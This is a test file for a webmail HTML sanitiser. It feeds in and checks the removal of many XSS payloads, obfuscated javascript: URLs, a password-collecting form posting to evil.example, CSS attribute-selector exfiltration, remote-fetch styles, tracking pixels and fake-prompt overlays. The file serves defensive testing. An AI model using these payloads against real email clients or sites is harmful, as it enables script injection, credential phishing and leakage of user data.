import { describe, expect, it } from "vitest";
import {
  htmlToText,
  sanitizeComposeHtml,
  sanitizeEmailHtml,
  sanitizeInlineStyle,
  sanitizeStylesheet,
  textToHtml,
  type SanitizeOptions,
} from "@/lib/server/sanitize";

const base: SanitizeOptions = {
  remoteImages: "block",
  proxyUrl: (url) => `/mailapi/image?u=${encodeURIComponent(url)}&s=sig`,
  cidUrl: (cid) => (cid === "logo@example.org" ? "/mailapi/attachment?cid=logo" : null),
};

function clean(html: string, options: Partial<SanitizeOptions> = {}) {
  return sanitizeEmailHtml(html, { ...base, ...options });
}

describe("scripts", () => {
  it("removes script elements together with their code", () => {
    const { html } = clean('<p>Hello</p><script>alert(document.cookie)</script><SCRIPT src="https://evil.example/x.js"></SCRIPT>');
    expect(html).toBe("<p>Hello</p>");
  });

  it("removes script hidden in broken or nested markup", () => {
    for (const attack of [
      "<scr<script>ipt>alert(1)</scr</script>ipt>",
      "<p><script\n>alert(1)</script\n></p>",
      '<svg><script>alert(1)</script></svg>',
      '<svg onload="alert(1)"><circle r="5"/></svg>',
      '<math><mtext><script>alert(1)</script></mtext></math>',
      "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
      '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
      '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
      '<template><script>alert(1)</script></template>',
    ]) {
      const { html } = clean(attack);
      expect(html.toLowerCase()).not.toMatch(/<script|<svg|<math|<iframe|<object|<embed|onerror\s*=|onload\s*=/);
      // Anything left over is escaped text, never an executable form.
      expect(html).not.toMatch(/<[a-z]+[^>]*\son\w+\s*=/i);
    }
  });

  it("removes meta refresh, base and link elements", () => {
    const { html } = clean(
      '<head><meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/a.css"><title>t</title></head><body><p>Body</p></body>',
    );
    expect(html).toBe("<div><p>Body</p></div>");
  });
});

describe("event handlers", () => {
  it("drops every on* attribute", () => {
    const { html } = clean(
      '<p onclick="steal()" ONMOUSEOVER="steal()" onfocus = "steal()">Hi</p><img src="https://example.org/a.png" onerror="steal()"><a href="https://example.org" onclick="steal()">x</a><div on-click="x" onpointerenter=steal()>y</div>',
    );
    expect(html).not.toMatch(/\son[a-z-]*\s*=/i);
    expect(html).toContain("<p>Hi</p>");
  });
});

describe("forms", () => {
  it("removes forms and every kind of input, keeping the readable text", () => {
    const { html } = clean(
      '<form action="https://evil.example/collect" method="post"><p>Sign in again</p><input name="password" type="password"><button formaction="https://evil.example">Go</button><select><option>a</option></select><textarea>t</textarea></form>',
    );
    expect(html).not.toMatch(/<form|<input|<button|<select|<textarea|formaction|action=/i);
    expect(html).toContain("Sign in again");
  });
});

describe("links", () => {
  it("opens web links in a new tab without handing over the opener", () => {
    const { html } = clean('<a href="https://example.org/page?a=1&b=2" target="_self" rel="opener">Open</a>');
    expect(html).toBe('<a href="https://example.org/page?a=1&amp;b=2" target="_blank" rel="noopener noreferrer">Open</a>');
  });

  it("keeps mailto links", () => {
    expect(clean('<a href="mailto:hana@example.org">Write</a>').html).toContain('href="mailto:hana@example.org"');
  });

  it("removes javascript: and other dangerous schemes, however they are disguised", () => {
    for (const href of [
      "javascript:alert(1)",
      "JaVaScRiPt:alert(1)",
      " javascript:alert(1)",
      "java\tscript:alert(1)",
      "java\nscript:alert(1)",
      "&#106;avascript:alert(1)",
      "&#x6A;avascript:alert(1)",
      "javascript&colon;alert(1)",
      "\u0001javascript:alert(1)",
      "vbscript:msgbox(1)",
      "data:text/html,<script>alert(1)</script>",
      "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
      "file:///etc/passwd",
      "blob:https://example.org/abc",
      "ftp://example.org/file",
    ]) {
      const { html } = clean(`<a href="${href}">click</a>`);
      expect(html, href).not.toMatch(/href=/i);
      expect(html, href).toContain("click");
    }
  });

  it("removes links that would point into the webmail itself", () => {
    for (const href of ["/mailapi/auth/logout", "//evil.example/x", "settings", "#top", "?folder=Trash"]) {
      expect(clean(`<a href="${href}">x</a>`).html, href).toBe("<a>x</a>");
    }
  });
});

describe("styles", () => {
  it("removes external style sheets and @import", () => {
    const { html } = clean(
      '<link rel="stylesheet" href="https://evil.example/track.css"><style>@import url("https://evil.example/a.css"); @import "https://evil.example/b.css"; p { color: red }</style><p>Hi</p>',
    );
    expect(html).not.toContain("evil.example");
    expect(html).not.toContain("@import");
    expect(html).toContain("color: red");
  });

  it("blocks CSS that leaks data through attribute selectors", () => {
    // The classic keylogger: one request per matching value.
    const { html } = clean(
      '<style>input[value^="a"] { background-image: url(https://evil.example/a) } a[href*="token"]::after { content: url("https://evil.example/t") } p { color: blue }</style><p>Hi</p>',
    );
    expect(html).not.toContain("evil.example");
    expect(html).not.toMatch(/url\s*\(/i);
    expect(html).toContain("color: blue");
  });

  it("blocks remote fonts and every other at-rule that can fetch", () => {
    const css = sanitizeStylesheet(
      '@font-face { font-family: x; src: url(https://evil.example/f.woff2) } @namespace url(https://evil.example); @media (max-width: 600px) { p { margin: 0 } } @keyframes k { from { background: url(https://evil.example/k) } }',
    );
    expect(css).not.toContain("evil.example");
    expect(css).not.toContain("@font-face");
    expect(css).toContain("@media (max-width: 600px)");
  });

  it("drops declarations that fetch or run something, in style blocks and attributes", () => {
    for (const declaration of [
      "background: url(https://evil.example/p.gif)",
      "background: URL( 'https://evil.example/p.gif' )",
      "background-image: image-set('https://evil.example/p.gif' 1x)",
      "list-style: url(//evil.example/p.gif)",
      "width: expression(alert(1))",
      "behavior: url(evil.htc)",
      "-moz-binding: url(https://evil.example/x.xml#x)",
      "background: u\\72l(https://evil.example/p.gif)",
      "background: \\75rl(https://evil.example/p.gif)",
      "--x: url(https://evil.example/p.gif)",
      "filter: progid:DXImageTransform.Microsoft.AlphaImageLoader(src='https://evil.example/p.gif')",
      "content: 'javascript:alert(1)'",
    ]) {
      expect(sanitizeInlineStyle(`color: red; ${declaration}`), declaration).toBe("color:red");
      const sheet = sanitizeStylesheet(`p { color: red; ${declaration} }`);
      expect(sheet, declaration).not.toMatch(/evil|expression|behavior|binding|progid|javascript/i);
    }
  });

  it("drops layers that could cover the page with a fake prompt", () => {
    expect(sanitizeInlineStyle("position: fixed; top: 0; color: red")).toBe("top:0;color:red");
    expect(sanitizeInlineStyle("position:relative")).toBe("position:relative");
  });

  it("cannot be used to close the style element or the wrapper rule", () => {
    const { html } = clean('<style>p { color: red } </style><script>alert(1)</script><style> x { content: "</style><img src=x onerror=alert(1)>" }</style><p>Hi</p>');
    // The browser ends the style element at the first closing tag, so the rest is markup
    // and is sanitised as markup: the image loses its handler and its source.
    expect(html).not.toMatch(/<script|onerror|src=/i);
    expect(sanitizeInlineStyle("color: red } body { background: url(https://evil.example/x)")).toBe("");
    expect(sanitizeStylesheet('a { content: "</style><script>alert(1)</script>" }')).not.toContain("<");
  });

  it("keeps ordinary inline formatting", () => {
    const { html } = clean('<p style="color: #333; font-size: 14px; margin: 0 auto !important">Hi</p>');
    expect(html).toBe('<p style="color:#333;font-size:14px;margin:0 auto !important">Hi</p>');
  });

  it("removes a style attribute when nothing safe is left", () => {
    expect(clean('<p style="background:url(https://evil.example/x)">Hi</p>').html).toBe("<p>Hi</p>");
  });

  it("drops the background attribute", () => {
    expect(clean('<table background="https://evil.example/bg.png"><tr><td background="https://evil.example/c.png">x</td></tr></table>').html).not.toContain("evil.example");
  });
});

describe("remote images", () => {
  it("replaces remote images with a blank until the user asks for them", () => {
    const result = clean('<img src="https://tracker.example/open.gif?id=123" width="1" height="1" alt="">');
    expect(result.hasRemoteImages).toBe(true);
    expect(result.html).not.toContain("tracker.example");
    expect(result.html).toContain('src="data:image/gif;base64,');
  });

  it("routes remote images through the proxy when the user asked for them", () => {
    const result = clean('<img src="https://cdn.example/photo.jpg" alt="Photo">', { remoteImages: "proxy" });
    expect(result.hasRemoteImages).toBe(true);
    expect(result.html).toBe('<img src="/mailapi/image?u=https%3A%2F%2Fcdn.example%2Fphoto.jpg&amp;s=sig" alt="Photo" />');
  });

  it("never lets a remote address reach the page by another route", () => {
    const result = clean(
      '<img srcset="https://tracker.example/a.png 1x, https://tracker.example/b.png 2x" src="//tracker.example/c.png"><img src="http://tracker.example/d.png" lowsrc="https://tracker.example/e.png" dynsrc="https://tracker.example/f.png"><picture><source srcset="https://tracker.example/g.png"><img src="https://tracker.example/h.png"></picture><video poster="https://tracker.example/i.png" src="https://tracker.example/j.mp4"></video><audio src="https://tracker.example/k.mp3"></audio><input type="image" src="https://tracker.example/l.png"><body background="https://tracker.example/m.png"></body>',
      { remoteImages: "proxy", proxyUrl: () => "/mailapi/image?proxied" },
    );
    expect(result.html).not.toContain("tracker.example");
  });

  it("reports no remote images for a message without any", () => {
    expect(clean("<p>Plain</p>").hasRemoteImages).toBe(false);
  });

  it("resolves cid: images to attachments of the same message and drops unknown ones", () => {
    expect(clean('<img src="cid:logo@example.org">').html).toBe('<img src="/mailapi/attachment?cid=logo" />');
    expect(clean('<img src="cid:missing@example.org" alt="x">').html).toBe('<img alt="x" />');
  });

  it("allows small embedded pictures but not embedded documents", () => {
    expect(clean('<img src="data:image/png;base64,iVBORw0KGgo=">').html).toContain("data:image/png;base64,iVBORw0KGgo=");
    expect(clean('<img src="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+">').html).toBe("<img />");
    expect(clean('<img src="data:text/html,<script>alert(1)</script>">').html).toBe("<img />");
    expect(clean('<img src="javascript:alert(1)">').html).toBe("<img />");
  });
});

describe("structure", () => {
  it("keeps ordinary message markup intact", () => {
    const { html } = clean('<table width="600" cellpadding="0"><tr><td align="center" bgcolor="#ffffff"><h1>Invoice</h1><p>Total: <b>42</b></p></td></tr></table>');
    expect(html).toBe('<table width="600" cellpadding="0"><tr><td align="center" bgcolor="#ffffff"><h1>Invoice</h1><p>Total: <b>42</b></p></td></tr></table>');
  });

  it("survives deeply nested markup without failing", () => {
    const deep = "<div>".repeat(5000) + "x" + "</div>".repeat(5000);
    expect(() => clean(deep)).not.toThrow();
  });
});

describe("compose sanitiser", () => {
  it("keeps formatting and strips everything that loads or runs", () => {
    const html = sanitizeComposeHtml(
      '<style>p{color:red}</style><p class="x" id="y" style="color:red">Hi <b>there</b></p><img src="https://tracker.example/o.gif"><script>alert(1)</script><a href="javascript:alert(1)">a</a><a href="https://example.org">b</a>',
    );
    expect(html).toBe('<p style="color:red">Hi <b>there</b></p><a>a</a><a href="https://example.org" target="_blank" rel="noopener noreferrer">b</a>');
  });
});

describe("compose styles", () => {
  it("keeps text formatting and drops anything that can move or cover content", () => {
    expect(sanitizeInlineStyle("color: red; font-weight: bold; margin: 0 0 0 0.8ex; border-left: 1px solid #ccc", "compose")).toBe(
      "color:red;font-weight:bold;margin:0 0 0 0.8ex;border-left:1px solid #ccc",
    );
    for (const hostile of [
      "position: absolute; top: 0; left: 0",
      "z-index: 9999",
      "margin-top: -400px",
      "margin: 0 -50px",
      "transform: translateY(-300px)",
      "float: right",
      "display: block; opacity: 0",
      "width: calc(100% + 500px)",
      "inset: 0",
      "background: url(https://evil.example/x)",
    ]) {
      expect(sanitizeInlineStyle(`${hostile}; color: red`, "compose"), hostile).toBe("color:red");
    }
  });

  it("applies those rules to quoted mail placed in the editor", () => {
    expect(sanitizeComposeHtml('<div style="position:absolute;top:0;left:0;width:100%;height:100%;z-index:99;color:red">Click here</div>')).toBe(
      '<div style="width:100%;height:100%;color:red">Click here</div>',
    );
  });
});

describe("text conversion", () => {
  it("turns HTML into readable text", () => {
    expect(htmlToText("<p>Hello <b>Hana</b>,</p><p>Tea &amp; cake at 3 &lt; 4?</p><ul><li>One</li><li>Two</li></ul><script>x()</script>")).toBe(
      "Hello Hana,\nTea & cake at 3 < 4?\n\n- One\n\n- Two",
    );
  });

  it("escapes text on its way into HTML", () => {
    expect(textToHtml('<script>alert("x")</script>\nline & two')).toBe("&lt;script&gt;alert(&quot;x&quot;)&lt;/script&gt;<br>line &amp; two");
  });
});
